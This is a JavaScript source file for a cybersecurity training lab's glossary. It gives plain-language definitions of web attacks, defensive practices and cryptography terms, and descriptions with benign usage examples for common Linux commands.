  t("sql", "Web", "SQL", "The language used to ask a database for information, as in SELECT name FROM users.", { names: ["SQL"], see: ["database", "sql-injection"] });
  t("query", "Web", "Query", "A question put to a database or a search tool.", { names: ["query", "queries"], see: ["sql", "siem"] });
  t("sql-injection", "Web", "SQL injection", "Typing pieces of SQL into a form or web address so that the database runs them. It works when an app glues your input straight into its query.", { names: ["SQL injection", "SQLi"], why: "It can expose or change the whole database. Parameterized queries stop it.", see: ["union-select", "prepared-statement", "sql"] });
  t("union-select", "Web", "UNION SELECT", "SQL that adds the results of a second question to the first. In an injection it makes a harmless page show data from another table.", { names: ["UNION SELECT"], see: ["sql-injection", "sql"] });
  t("prepared-statement", "Web", "Parameterized query", "A safe way to build a database query. The SQL and the user input travel separately, so input can never turn into commands.", { names: ["parameterized query", "parameterized queries", "prepared statement", "prepared statements", "unsafe query builder", "query builder"], see: ["sql-injection", "input-validation"] });
  t("xss", "Web", "XSS (cross-site scripting)", "Getting a website to show your own JavaScript to other visitors, so that it runs in their browser. Stored XSS stays on the site, for example in a review.", { names: ["XSS", "stored XSS", "reflected XSS", "cross-site scripting"], why: "It can steal sessions or act in the name of a visitor. Escaping what the page shows stops it.", see: ["escaping", "cookie", "javascript"] });
  t("escaping", "Web", "Escaping", "Turning special characters into harmless text before showing them. The page then prints <script> on screen instead of running it.", { names: ["escape HTML", "escapes HTML", "escaping", "escape_html", "output encoding"], see: ["xss", "html"] });
  t("idor", "Web", "IDOR", "Short for insecure direct object reference. You change a number in a web address, such as id=1041 to id=1042, and see the data of someone else because the app never checks who is asking.", { names: ["IDOR", "invoice ownership", "invoice leak"], see: ["authorization", "parameter"] });
  t("lfi", "Web", "Path traversal and LFI", "Tricking a website into opening files it should not, often by adding ../ to climb out of the allowed folder. LFI stands for local file inclusion.", { names: ["LFI", "path traversal", "directory traversal", "local file inclusion"], see: ["parameter", "input-validation", "path"] });
  t("command-injection", "Web", "Command injection", "Adding your own shell command to input that a website passes to the system. After a ; or | the server runs yours as well.", { names: ["command injection", "ping tool"], why: "The attacker can run commands on the server itself.", see: ["shell", "input-validation", "reverse-shell"] });
  t("input-validation", "Web", "Input validation", "Checking that input looks the way it should before using it, and refusing the rest.", { names: ["input validation", "validate input"], see: ["sql-injection", "command-injection"] });
  t("authentication", "Web", "Authentication", "Proving who you are, for example with a password.", { names: ["authentication", "authenticate"], see: ["authorization", "mfa"] });
  t("authorization", "Web", "Authorization", "Deciding what you may do once the system knows who you are.", { names: ["authorization", "access control"], see: ["authentication", "idor"] });
  t("pentest", "Attack", "Penetration test", "An attack carried out with the permission of the owner, to find weaknesses before criminals do. It ends with a report.", { names: ["penetration test", "penetration testing", "pentest", "pentester"], see: ["scope", "reconnaissance"] });
  t("scope", "Attack", "Scope", "The list of systems you have permission to test. Anything outside it is off limits, and testing it can be a crime.", { names: ["scope", "in scope", "out of scope"], see: ["pentest"] });
  t("reconnaissance", "Attack", "Reconnaissance", "Gathering information before doing anything else: which machines exist, what they run and who uses them.", { names: ["reconnaissance", "recon"], see: ["enumeration", "port-scan", "ping-sweep"] });
  t("enumeration", "Attack", "Enumeration", "Listing the details of a target, such as users, shares, pages and software versions, to find a weak spot.", { names: ["enumeration", "enumerate"], see: ["reconnaissance", "banner"] });
  t("ping-sweep", "Attack", "Ping sweep", "Checking every address in a range to see which machines are switched on.", { names: ["ping sweep", "host discovery"], see: ["cmd:nmap", "icmp", "cidr"] });
  t("port-scan", "Attack", "Port scan", "Trying many ports on a machine to see which ones answer.", { names: ["port scan", "port scans", "port scanning", "port scanner", "scanning the network"], why: "It shows an attacker the possible ways in, and it is often the first sign of trouble a defender sees.", see: ["cmd:nmap", "open-port", "port"] });
  t("banner", "Attack", "Banner", "The short greeting a service sends when you connect. It often gives away the software name and version.", { names: ["banner", "banners", "banner grabbing"], see: ["enumeration", "cve", "cmd:nc"] });
  t("vulnerability", "Attack", "Vulnerability", "A weakness that lets someone do what they should not be able to do.", { names: ["vulnerability", "vulnerabilities", "vulnerable"], see: ["exploit", "cve", "patch"] });
  t("exploit", "Attack", "Exploit", "A method or program that takes advantage of a vulnerability.", { names: ["exploit", "exploits"], see: ["vulnerability", "payload"] });
  t("cve", "Attack", "CVE", "A public ID number for a known vulnerability, such as CVE-2021-44228. Everyone can then talk about the same problem.", { names: ["CVE", "CVEs"], see: ["vulnerability", "patch"] });
  t("zero-day", "Attack", "Zero-day", "A vulnerability that attackers know about before the maker has a fix.", { names: ["zero-day", "zero day"], see: ["vulnerability", "patch"] });
  t("payload", "Attack", "Payload", "The part of an attack that does the actual work once it gets in.", { names: ["payload", "payloads"], see: ["exploit", "reverse-shell"] });
  t("brute-force", "Attack", "Brute force", "Trying password after password until one works.", { names: ["brute force", "brute-force", "brute forcing", "password guessing", "guessing passwords"], why: "Long passwords, keys and automatic bans make it useless.", see: ["wordlist", "fail2ban", "cmd:hydra"] });
  t("wordlist", "Attack", "Wordlist", "A file full of likely passwords or page names, one per line, that a tool tries in turn.", { names: ["wordlist", "wordlists"], see: ["brute-force", "cracking"] });
  t("credential-stuffing", "Attack", "Credential stuffing", "Trying names and passwords leaked from one site on other sites. It works because people reuse passwords.", { names: ["credential stuffing", "reuse passwords", "password reuse", "reused password"], see: ["brute-force", "mfa"] });
  t("credentials", "Attack", "Credentials", "Whatever you log in with: a user name and password, or a key.", { names: ["credentials", "credential"], see: ["authentication", "ssh-key"] });
  t("cracking", "Attack", "Password cracking", "Working out a password from its hash by hashing guesses until one matches. Nothing is reversed; it is fast guessing.", { names: ["password cracking", "crack", "cracking", "cracked"], see: ["hash", "cmd:john", "salt"] });
  t("foothold", "Attack", "Foothold", "The first access an attacker gets on a system, usually as a normal user.", { names: ["foothold", "initial access"], see: ["privilege-escalation", "shell"] });
  t("privilege-escalation", "Attack", "Privilege escalation", "Going from a limited user to a more powerful one, usually root.", { names: ["privilege escalation", "privesc", "type:privesc"], why: "It often works through a small mistake, such as a sudo rule that is too generous.", see: ["root", "sudoers", "suid"] });
  t("reverse-shell", "Attack", "Reverse shell", "A shell where the victim machine connects out to the attacker. Many firewalls block incoming connections but let outgoing ones through.", { names: ["reverse shell", "reverse shells"], see: ["cmd:nc", "shell", "cmd:ss"] });
  t("backdoor", "Attack", "Backdoor", "A hidden way back into a system that skips the normal login.", { names: ["backdoor", "backdoors", "hidden account"], see: ["persistence", "cmd:useradd"] });
  t("persistence", "Attack", "Persistence", "What an attacker does to keep access after a restart or a password change, such as adding an account, a key or a scheduled job.", { names: ["persistence", "type:useradd"], see: ["backdoor", "cron", "ssh-key"] });
  t("lateral-movement", "Attack", "Lateral movement", "Moving from one broken-into machine to others on the same network.", { names: ["lateral movement", "pivot", "pivoting"], see: ["segmentation", "credentials"] });
  t("exfiltration", "Attack", "Exfiltration", "Copying stolen data out of the network.", { names: ["exfiltration", "exfiltrate"], see: ["kill-chain", "cmd:scp"] });
  t("kill-chain", "Attack", "Kill chain", "The usual stages of an attack: look around, break in, gain control, stay, then steal or destroy. Stopping any stage can stop the attack.", { names: ["kill chain"], see: ["reconnaissance", "privilege-escalation", "exfiltration"] });
  t("malware", "Attack", "Malware", "Any software made to do harm, including viruses, worms and ransomware.", { names: ["malware", "virus", "trojan", "worm"], see: ["ransomware", "ioc"] });
  t("ransomware", "Attack", "Ransomware", "Malware that encrypts your files and demands money for the key. Backups kept offline are the best answer to it.", { names: ["ransomware"], see: ["malware", "encryption", "containment"] });
  t("phishing", "Attack", "Phishing", "A fake message that tricks someone into giving up a password or opening a harmful file.", { names: ["phishing", "spear phishing"], see: ["social-engineering", "mfa"] });
  t("social-engineering", "Attack", "Social engineering", "Tricking people instead of computers, for example by pretending to be IT support.", { names: ["social engineering"], see: ["phishing"] });
  t("sniffing", "Attack", "Sniffing", "Reading network traffic as it passes by. Encryption makes what is captured useless.", { names: ["sniffing", "sniff", "sniffer", "eavesdropping"], see: ["cmd:tcpdump", "packet", "encryption"] });
  t("mitm", "Attack", "Man in the middle", "An attacker who secretly sits between two machines and can read or change what they send.", { names: ["man in the middle", "man-in-the-middle", "MITM"], see: ["arp-spoofing", "tls", "sniffing"] });
  t("spoofing", "Attack", "Spoofing", "Pretending to be another machine or person by faking an address or a name.", { names: ["spoofing", "spoofed", "spoof"], see: ["arp-spoofing", "dns-spoofing"] });
  t("ddos", "Attack", "DoS and DDoS", "Overloading a service so that real users cannot reach it. In a DDoS the traffic comes from many machines at once.", { names: ["DoS", "DDoS", "denial of service", "SYN flood"], see: ["bandwidth", "handshake"] });
  t("red-team", "Attack", "Red team", "The people who play the attacker in an exercise.", { names: ["red team", "red vs blue", "red-vs-blue"], see: ["blue-team", "pentest"] });
  t("beacon", "Attack", "Beacon", "The regular call of malware to its controller, to ask for new orders.", { names: ["beacon", "beacons", "beaconing", "phoning home"], see: ["malware", "dns-tunnel", "cmd:tcpdump"] });
  t("dns-tunnel", "Attack", "DNS tunnel", "Smuggling data out of a network inside DNS questions.", { names: ["DNS tunnel", "DNS tunnelling", "DNS tunneling"], why: "Almost every network lets DNS out, so it slips past many firewalls.", see: ["dns", "exfiltration", "beacon"] });
  t("blue-team", "Defense", "Blue team", "The people who defend: they watch, harden and respond.", { names: ["blue team"], see: ["red-team", "soc"] });
  t("soc", "Defense", "SOC", "Security operations center. The team, and the room, that watches for attacks around the clock.", { names: ["SOC", "SOC console", "SOC analyst"], see: ["siem", "alert", "incident-response"] });
  t("siem", "Defense", "SIEM", "A system that collects the logs of all machines in one place, lets you search them and raises alerts. The Log Search window works like a small one.", { names: ["SIEM", "Log Search"], see: ["log", "alert", "detection-rule"] });
  t("alert", "Defense", "Alert", 'A message that something matched a detection rule. It says "look here"; it does not prove an attack.', { names: ["alert", "alerts"], see: ["false-positive", "detection-rule", "severity"] });
  t("detection-rule", "Defense", "Detection rule", "A description of suspicious behaviour that a system watches for, such as more than five failed logins in a minute.", { names: ["detection rule", "detection rules", "threshold"], see: ["alert", "siem", "false-positive"] });
  t("false-positive", "Defense", "False positive", "An alert about something harmless. Too many of them and people stop looking.", { names: ["false positive", "false positives", "false alarm"], see: ["alert", "detection-rule"] });
  t("severity", "Defense", "Severity", "How serious an alert or weakness is. Work on the highest first.", { names: ["severity"], see: ["alert", "triage"] });
  t("triage", "Defense", "Triage", "Quickly sorting alerts to decide what needs attention first.", { names: ["triage"], see: ["severity", "incident-response"] });
  t("incident", "Defense", "Incident", "An event that harms or threatens a system or its data, such as a break-in.", { names: ["incident", "incidents"], see: ["incident-response", "breach"] });
  t("incident-response", "Defense", "Incident response", "The planned steps after an attack is noticed: understand it, contain it, remove it, recover, and learn from it.", { names: ["incident response"], see: ["containment", "forensics", "incident"] });
  t("breach", "Defense", "Breach", "When someone gets into a system or to data they had no right to.", { names: ["breach", "breached", "intrusion"], see: ["incident", "exfiltration"] });
  t("containment", "Defense", "Containment", "Stopping an attack from spreading, for example by cutting a machine off from the network, before you clean up.", { names: ["containment", "contain the", "isolated host"], see: ["cmd:isolate", "incident-response"] });
  t("forensics", "Defense", "Forensics", "Collecting and studying evidence to work out what happened. Avoid changing the evidence while you do it.", { names: ["forensics", "forensic"], see: ["log", "timeline", "ioc"] });
  t("timeline", "Defense", "Timeline", "The events of an attack put in order of time. It shows how one step led to the next.", { names: ["timeline"], see: ["forensics", "log"] });
  t("ioc", "Defense", "Indicator of compromise", "A trace that suggests a break-in, such as a known bad address, a strange file or an account nobody created. Often shortened to IOC.", { names: ["indicator of compromise", "indicators of compromise", "IOC", "IOCs"], see: ["threat-hunting", "forensics"] });
  t("threat-hunting", "Defense", "Threat hunting", "Searching the logs for attackers that no alert has caught.", { names: ["threat hunting", "hunt", "hunting"], see: ["siem", "ioc"] });
  t("firewall", "Defense", "Firewall", "A filter that decides which network traffic is let through and which is blocked.", { names: ["firewall", "firewalls", "firewall rule", "firewall rules"], see: ["default-deny", "cmd:ufw", "port"] });
  t("default-deny", "Defense", "Default deny", "Blocking everything first and then allowing only what is needed. Anything you forget about stays closed.", { names: ["default deny", "deny incoming by default", "deny by default", "allowlist"], see: ["firewall", "least-privilege"] });
  t("rule-order", "Defense", "Rule order", "Firewall rules are read from top to bottom, and the first one that fits decides.", { names: ["rule order", "rule number"], see: ["firewall", "cmd:ufw", "default-deny"] });
  t("ids", "Defense", "IDS and IPS", "Systems that watch network traffic for attacks. An IDS raises an alert, and an IPS also blocks the traffic.", { names: ["IDS", "IPS", "intrusion detection"], see: ["alert", "firewall"] });
  t("fail2ban", "Defense", "fail2ban", "A program that reads the logs and blocks an address after too many failed logins.", { names: ["fail2ban"], see: ["brute-force", "cmd:fail2ban-client", "firewall"] });
  t("hardening", "Defense", "Hardening", "Making a system harder to attack by removing what is not needed and tightening what is.", { names: ["harden", "hardening", "hardened"], see: ["attack-surface", "patch", "least-privilege"] });
  t("attack-surface", "Defense", "Attack surface", "Everything an attacker could try: open ports, web pages, accounts and people. Less is better.", { names: ["attack surface"], see: ["hardening", "port"] });
  t("least-privilege", "Defense", "Least privilege", "Giving each person and program only the rights they need and nothing more.", { names: ["least privilege"], see: ["sudoers", "permissions"] });
  t("defense-in-depth", "Defense", "Defense in depth", "Using several layers of protection, so that one failure is not the end.", { names: ["defense in depth"], see: ["firewall", "segmentation"] });
  t("patch", "Defense", "Patch", "An update that fixes a problem. Many break-ins use holes that already had one.", { names: ["patch", "patches", "patched", "patching"], see: ["vulnerability", "cve"] });
  t("mfa", "Defense", "Multi-factor authentication", "Asking for a second proof besides the password, such as a code on your phone. A stolen password alone is then not enough.", { names: ["multi-factor authentication", "two-factor authentication", "MFA", "2FA"], see: ["authentication", "phishing"] });
  t("sshd-config", "Defense", "sshd_config", "The settings file of the SSH server. PermitRootLogin decides whether root may log in, and PasswordAuthentication decides whether passwords are accepted.", { names: ["sshd_config", "/etc/ssh/sshd_config", "PermitRootLogin", "PasswordAuthentication"], see: ["ssh-protocol", "ssh-key", "hardening"] });
  t("honeypot", "Defense", "Honeypot", "A fake system set up to attract attackers. Nobody has a reason to touch it, so any visit is suspicious.", { names: ["honeypot", "honeypots"], see: ["alert", "ioc"] });
  t("backup", "Defense", "Backup", "A copy of your data kept somewhere else. One left on a public website is a gift to attackers.", { names: ["backup", "backups"], see: ["ransomware"] });
  t("encryption", "Crypto", "Encryption", "Scrambling data so that only someone with the right key can read it.", { names: ["encryption", "encrypt", "encrypted"], see: ["symmetric", "public-key", "encoding"] });
  t("decryption", "Crypto", "Decryption", "Turning encrypted data back into readable data with the right key.", { names: ["decryption", "decrypt", "decrypted"], see: ["encryption"] });
  t("encoding", "Crypto", "Encoding", "Writing data in another form, such as base64, so that it travels safely. There is no key, so it keeps nothing secret.", { names: ["encoding", "encoded", "decode"], see: ["cmd:base64", "encryption"] });
  t("plaintext", "Crypto", "Plain text", "Data that anyone can read, because it is not encrypted.", { names: ["plain text", "plaintext", "cleartext", "unencrypted"], see: ["encryption", "sniffing"] });
  t("symmetric", "Crypto", "Symmetric encryption", "Encryption where the same key locks and unlocks. It is fast, but both sides need to share the key safely. AES is the usual choice.", { names: ["symmetric encryption", "symmetric", "AES", "AES-256"], see: ["public-key", "encryption"] });
  t("public-key", "Crypto", "Public and private key", "A matched pair of keys. You can give the public one to anybody. The private one stays with you, and only it can undo what the public one locked.", { names: ["public key", "public keys", "private key", "private keys", "key pair", "asymmetric encryption"], see: ["ssh-key", "signature", "tls"] });
  t("ssh-key", "Crypto", "SSH key", "A pair of files used to log in without a password. The server holds the public half, in authorized_keys, and you keep the private half secret.", { names: ["SSH key", "SSH keys", "authorized_keys", "id_ed25519"], why: "A key cannot realistically be guessed, so servers that accept only keys shrug off password guessing.", see: ["public-key", "ssh-protocol"] });
  t("hash", "Crypto", "Hash", "A fixed-length fingerprint of some data. The same input always gives the same hash, and you cannot run it backwards to get the input.", { names: ["hash", "hashes", "hashed", "hashing", "password hash", "password hashes"], why: "Good systems store the hash of a password, never the password itself.", see: ["cracking", "salt", "md5"] });
  t("md5", "Crypto", "MD5", "An old, very fast hash. That speed makes it a bad choice for passwords, because attackers can try billions of guesses per second.", { names: ["MD5"], see: ["hash", "cracking", "bcrypt"] });
  t("sha256", "Crypto", "SHA-256", "A modern hash with no known practical weakness. Good for checking files. For passwords use a slow one such as bcrypt.", { names: ["SHA-256", "SHA256"], see: ["hash", "cmd:sha256sum", "bcrypt"] });
  t("bcrypt", "Crypto", "bcrypt", "A hash made for passwords. It is slow on purpose, which makes guessing expensive. Argon2 is a newer one built on the same idea.", { names: ["bcrypt", "Argon2"], see: ["hash", "salt"] });
  t("salt", "Crypto", "Salt", "Random text added to a password before hashing. Two people with the same password then get different hashes.", { names: ["salt", "salted", "salts"], see: ["hash", "cracking"] });
  t("integrity", "Crypto", "Integrity", "Being sure that data was not changed. Comparing hashes is a common way to check.", { names: ["integrity", "checksum", "checksums"], see: ["hash", "signature"] });
  t("signature", "Crypto", "Digital signature", "A mark made with a private key that anyone can check with the public key. It shows who made something and that it was not changed.", { names: ["digital signature", "digital signatures"], see: ["public-key", "certificate"] });
  t("tls", "Crypto", "TLS", "The encryption behind the padlock in your browser. It hides the traffic and checks that you reached the right server. SSL is its outdated ancestor.", { names: ["TLS", "SSL", "TLS/SSL", "SSL/TLS"], see: ["https", "certificate"] });
  t("certificate", "Crypto", "Certificate", "A digital ID card for a website. A trusted company, called a certificate authority, signs it to confirm who controls the domain.", { names: ["certificate", "certificates", "certificate authority"], see: ["tls", "signature"] });

  // src/glossary/commands.js
  var c2 = (what, x = {}) => ({ what, ...x });
  var CMD = {
    /* files */
    ls: c2("Shows what is in a folder. It is usually the first thing you type after arriving somewhere new. Files whose names start with a dot stay hidden unless you add -a.", { see: ["cmd:cd", "hidden-file", "permissions"] }),
    cd: c2('Moves you into another folder. Two dots mean "one folder up" and ~ means your home folder.', { see: ["cmd:pwd", "home-folder", "path"] }),
    pwd: c2('Prints the folder you are standing in right now. The letters stand for "print working directory".', { see: ["cmd:cd", "path"] }),
    cat: c2("Prints a whole file to the screen. Best for short files; use less or head for long ones.", { see: ["cmd:less", "cmd:head", "cmd:grep"] }),
    less: c2("Shows a long file. On a real system it opens a page at a time and you press q to leave.", { u: "less file", e: ["less /var/log/auth.log"], see: ["cmd:cat", "cmd:tail"] }),
    more: c2("An older, simpler way to read a long file.", { same: "less", u: "more file", e: ["more access.log"] }),
    cp: c2("Copies a file and leaves the original alone. Make a copy before you edit a settings file, so you can go back.", { see: ["cmd:mv"] }),
    mv: c2("Moves a file, or renames it if you give a new name in the same folder.", { see: ["cmd:cp"] }),
    rm: c2("Deletes a file. There is no recycle bin on the command line, so check the name first.", { see: ["cmd:rmdir"] }),
    rmdir: c2("Deletes a folder, but only if it is empty. That makes it safer than rm -r.", { u: "rmdir folder", e: ["rmdir old-notes"], see: ["cmd:rm", "cmd:mkdir"] }),
    mkdir: c2("Makes a new folder.", { see: ["cmd:rmdir"] }),
    touch: c2('Creates an empty file, or updates the "last changed" time of one that exists.', { see: ["cmd:stat"] }),
    nano: c2("Opens a file for editing. System settings belong to root, so you usually need sudo in front of it.", { see: ["config-file", "cmd:sed", "cmd:sudo"] }),
    vim: c2("A powerful text editor found on nearly every server. In this lab it opens the same editor window as nano.", { same: "nano", u: "vim file", e: ["vim notes.txt"] }),
    vi: c2("The original version of vim.", { same: "nano", u: "vi file", e: ["vi notes.txt"] }),
    edit: c2("Opens a file in the editor window.", { same: "nano", u: "edit file", e: ["edit notes.txt"] }),
    stat: c2("Shows the details of one file: size, owner, permissions and when it last changed. Investigators use those times to work out what happened when.", { see: ["permissions", "cmd:ls"] }),
    file: c2("Looks at the contents of a file to guess what it really is. The name can lie: a program can be called invoice.pdf.", { see: ["cmd:strings", "malware"] }),
    diff: c2("Compares two files and prints only the lines that differ. Handy for spotting what someone changed in a settings file.", { see: ["config-file"] }),
    find: c2("Searches folders for files by name, age, owner or permission. It can also run a program on every result with -exec, which is why letting someone run find as root gives them full control.", { see: ["suid", "privilege-escalation", "cmd:grep"] }),
    chmod: c2("Changes who may read, write or run a file. The digits stand for owner, group and everyone else, where read is 4, write is 2 and run is 1. So 600 means only the owner can read and write.", { see: ["permissions", "cmd:chown"] }),
    chown: c2("Changes which user owns a file.", { see: ["permissions", "cmd:chmod"] }),
    /* text */
    grep: c2("Keeps only the lines that contain the text you ask for. It turns a log with thousands of lines into the few that matter.", { see: ["log", "pipe", "regex"] }),
    egrep: c2('The same as grep -E, where symbols such as | (meaning "or") work without extra typing.', { same: "grep", u: "egrep PATTERN file", e: ['egrep "Failed|Accepted" /var/log/auth.log'] }),
    awk: c2("Pulls columns out of text. $1 is the first word on each line, $2 the second, and so on. In a web log the first column is the visitor address.", { see: ["cmd:cut", "log", "pipe"] }),
    sed: c2("Finds and replaces text. With -i it changes the file itself, which makes it a quick way to flip one setting.", { see: ["config-file", "regex", "cmd:nano"] }),
    sort: c2("Puts lines in order. Add -n to sort by number and -r to put the biggest first.", { see: ["cmd:uniq", "pipe"] }),
    uniq: c2("Merges identical lines that sit next to each other. With -c it also counts them. Sort first, because it only compares neighbours.", { see: ["cmd:sort", "pipe"] }),
    cut: c2("Cuts one column out of each line, split on a character you choose with -d.", { see: ["cmd:awk"] }),
    tr: c2("Swaps or removes single characters, for example turning lower case into upper case.", { see: ["cmd:sed"] }),
    wc: c2('Counts lines, words and characters. With -l it counts only lines, which is a quick way to ask "how many?".', { see: ["cmd:grep", "pipe"] }),
    head: c2("Shows the first lines of a file. Good for seeing what a file looks like without printing all of it.", { see: ["cmd:tail"] }),
    tail: c2("Shows the last lines of a file, where the newest log entries are. With -f it keeps watching and prints new lines as they arrive.", { see: ["cmd:head", "log"] }),
    strings: c2("Pulls the readable text out of a program file. Addresses, passwords and messages often sit inside in plain sight.", { see: ["cmd:file", "malware"] }),
    xxd: c2("Shows the raw bytes of a file as hexadecimal numbers, with any readable text beside them.", { see: ["cmd:strings", "cmd:file"] }),
    hexdump: c2("Another tool that shows raw bytes.", { same: "xxd", u: "hexdump file", e: ["hexdump file.bin"] }),
    tee: c2('Writes what it receives to a file and also shows it on screen. "sudo tee" is the usual way to write to a file that only root may change.', { see: ["pipe", "redirect-output", "cmd:sudo"] }),
    echo: c2("Prints whatever text you give it. Together with > it is a fast way to make a small file.", { see: ["redirect-output"] }),
    printf: c2("Prints text like echo, with more control over the layout. It does not add a new line unless you write \\n.", { u: "printf 'text\\n'", e: ["printf 'hello\\n'"], see: ["cmd:echo"] }),
    /* identity */
    whoami: c2("Prints which user you are. After an attack step it answers the big question: am I root yet?", { see: ["root", "cmd:id"] }),
    id: c2("Shows your user number, your main group and every group you belong to. User number 0 is always root.", { see: ["uid", "group", "root"] }),
    groups: c2('Lists the groups a user belongs to. Membership of the sudo group usually means "may become root".', { u: "groups [user]", e: ["groups"], see: ["group", "cmd:id"] }),
    sudo: c2("Runs one command as root, the all-powerful user. sudo -l lists what you are allowed to run that way. Rules that are too generous are a classic way for attackers to take over a machine.", { see: ["root", "sudoers", "privilege-escalation"] }),
    su: c2("Switches to another user. It asks for the password of that user, while sudo asks for your own.", { see: ["cmd:sudo", "root"] }),
    passwd: c2("Changes a password. As root you can change anyone's, which is one way to lock an intruder out of a stolen account.", { see: ["etc-passwd", "cmd:usermod"] }),
    usermod: c2("Changes an existing account. -L locks its password and -U unlocks it. A locked password does not stop someone who logs in with an SSH key.", { see: ["account", "ssh-key"] }),
    useradd: c2("Creates a user account. An account nobody asked for is a warning sign, because attackers add them to get back in later.", { u: "useradd name", e: ["sudo useradd nora"], see: ["persistence", "account", "cmd:userdel"] }),
    adduser: c2("A friendlier way to create an account.", { same: "useradd", u: "adduser name", e: ["sudo adduser nora"] }),
    userdel: c2("Deletes a user account. With -r it removes their home folder too, so save any evidence first.", { see: ["cmd:useradd", "forensics"] }),
    deluser: c2("Another name for deleting an account.", { same: "userdel", u: "deluser name", e: ["sudo deluser support"] }),
    who: c2("Lists who is logged in at this moment and where they are connecting from.", { see: ["cmd:last", "cmd:w"] }),
    w: c2("Like who, and also shows what each person is running.", { same: "who", u: "w", e: ["w"] }),
    last: c2("Shows recent logins, newest first. A login from an address you do not recognise deserves a closer look.", { see: ["cmd:who", "log"] }),
    /* system */
    ps: c2(`Lists the programs that are running, who started them and their numbers. "ps aux" shows everyone's.`, { see: ["process", "pid", "cmd:kill"] }),
    top: c2("Shows running programs, with the busiest first. On a real system the list keeps updating.", { u: "top", e: ["top"], see: ["cmd:ps", "process"] }),
    kill: c2("Stops a program by its process number. Find the number with ps or ss first.", { see: ["pid", "cmd:ps", "cmd:pkill"] }),
    pkill: c2("Stops programs by name instead of number. With -u it stops everything a user is running, which throws them off the machine.", { see: ["cmd:kill", "process"] }),
    killall: c2("Stops every program with a given name.", { same: "pkill", u: "killall name", e: ["sudo killall nc"] }),
    ss: c2('Shows network connections. "ss -tulpn" lists what is listening for visitors, and "ss -tnp" lists who is connected right now.', { see: ["port", "socket", "reverse-shell"] }),
    netstat: c2("The older tool for the same job as ss.", { same: "ss", u: "netstat -tulpn", e: ["netstat -tulpn"] }),
    systemctl: c2("Starts, stops and checks background services such as the web server. Most services read their settings only when they start, so restart them after a change.", { see: ["service", "config-file", "cmd:journalctl"] }),
    service: c2("An older, shorter way to control services.", { same: "systemctl", u: "service NAME restart", e: ["sudo service ssh restart"] }),
    journalctl: c2("Reads the system journal, where Linux services write down what they do. -u picks one service.", { see: ["log", "service"] }),
    crontab: c2("Shows the jobs a user has scheduled to run on their own. Attackers hide here so that their program keeps coming back.", { see: ["cron", "persistence"] }),
    df: c2("Shows how full each disk is.", { u: "df", e: ["df"], see: ["cmd:free"] }),
    free: c2("Shows how much memory is in use and how much is left.", { u: "free", e: ["free"], see: ["cmd:df"] }),
    uname: c2("Prints the operating system and kernel version. Attackers check it for known holes, and defenders check it for missing updates.", { u: "uname -a", e: ["uname -a"], see: ["kernel", "patch"] }),
    hostname: c2("Prints the name of the machine you are on. Useful when you have several terminals open.", { u: "hostname", e: ["hostname"], see: ["host"] }),
    date: c2("Prints the current date and time.", { u: "date", e: ["date"] }),
    uptime: c2("Shows how long the machine has been running since its last restart.", { u: "uptime", e: ["uptime"] }),
    env: c2("Lists environment variables, the named settings your shell hands to programs. Passwords are sometimes left in them.", { u: "env", e: ["env"], see: ["environment-variable"] }),
    export: c2("Sets an environment variable for the programs you start from this shell.", { u: "export NAME=value", e: ["export TARGET=10.10.10.20"], see: ["environment-variable"] }),
    /* shell words */
    type: c2("Tells you what a command name refers to: a program on disk or something built into the shell.", { u: "type name", e: ["type cd"], see: ["cmd:which"] }),
    which: c2("Shows where a program is stored on disk.", { u: "which name", e: ["which nmap"], see: ["cmd:type", "path-variable"] }),
    for: c2("Repeats a command for each item in a list. It saves typing the same thing for ten machines.", { u: "for x in LIST; do COMMAND; done", e: ["for i in 20 30 40; do ping -c 1 10.10.10.$i; done"], see: ["script", "cmd:while"] }),
    while: c2("Repeats commands for as long as a test is true.", { u: "while TEST; do COMMAND; done", see: ["cmd:for", "script"] }),
    if: c2("Runs commands only when a test succeeds.", { u: "if TEST; then COMMAND; fi", see: ["script"] }),
    function: c2("Gives a name to a group of commands so you can run them all with one word.", { u: "function name { COMMANDS; }", see: ["script"] }),
    true: c2("Does nothing and reports success. Used in scripts.", { u: "true", see: ["script"] }),
    false: c2("Does nothing and reports failure. As a login shell it is a way to stop an account from logging in.", { u: "false", see: ["script"] }),
    bash: c2("The most common Linux shell, the program that reads what you type. Starting bash as root gives you a root shell.", { u: "bash [script]", e: ["bash scan.sh"], see: ["shell", "root", "script"] }),
    sh: c2("The basic shell that every Unix-like system has.", { same: "bash", u: "sh [script]", e: ["sh scan.sh"] }),
    dash: c2("A small, fast shell used for system scripts on Debian and Ubuntu.", { same: "bash", u: "dash [script]", e: ["dash scan.sh"] }),
    /* network */
    ip: c2('Shows how this machine is connected. "ip a" lists its addresses and "ip r" shows which way traffic leaves.', { see: ["ip-address", "network-interface", "routing-table"] }),
    ifconfig: c2("The older tool for showing addresses.", { same: "ip", u: "ifconfig", e: ["ifconfig"] }),
    ping: c2('Asks a machine "are you there?" and times the answer. No answer does not prove it is off, because many firewalls ignore ping.', { see: ["icmp", "latency", "cmd:nmap"] }),
    arp: c2("Shows which MAC address belongs to which IP address nearby. ip neigh is the newer way.", { see: ["arp", "mac-address", "cmd:ip"] }),
    traceroute: c2("Lists every router between you and another machine, in order. It shows where on the way a connection stops.", { see: ["hop", "ttl", "routing-table"] }),
    tracepath: c2("A simpler tool that lists the routers on the way.", { same: "traceroute", u: "tracepath host", e: ["tracepath www"] }),
    mtr: c2("Combines traceroute and ping: the routers on the way, with how well each one answers.", { same: "traceroute", u: "mtr host", e: ["mtr www"] }),
    ipcalc: c2("Does subnet sums for you: the first and last address of a network, and how many machines fit in it.", { see: ["subnet", "cidr", "broadcast"] }),
    getent: c2("Looks a name up the way programs do: first in /etc/hosts, then in DNS.", { see: ["hosts-file", "dns", "cmd:dig"] }),
    dig: c2("Asks DNS which address belongs to a name. Add a record type such as MX to ask for something else.", { see: ["dns", "dns-record", "zone-transfer"] }),
    nslookup: c2("A simpler tool that asks DNS for an address.", { same: "dig", u: "nslookup name", e: ["nslookup shop.tayri.lab"] }),
    host: c2("The shortest way to look a name up in DNS.", { same: "dig", u: "host name", e: ["host shop.tayri.lab"] }),
    whois: c2("Looks up who registered a domain name. It asks a public register, so the target never sees it.", { see: ["domain", "reconnaissance"] }),
    curl: c2("Fetches a web page as raw text and lets you control every part of the request. -i also shows the headers, -d sends form data and -b sends a cookie.", { see: ["http", "http-header", "cookie"] }),
    wget: c2("Downloads a file from the web and saves it to disk.", { u: "wget URL", e: ["wget http://shop.tayri.lab/robots.txt"], see: ["cmd:curl", "http"] }),
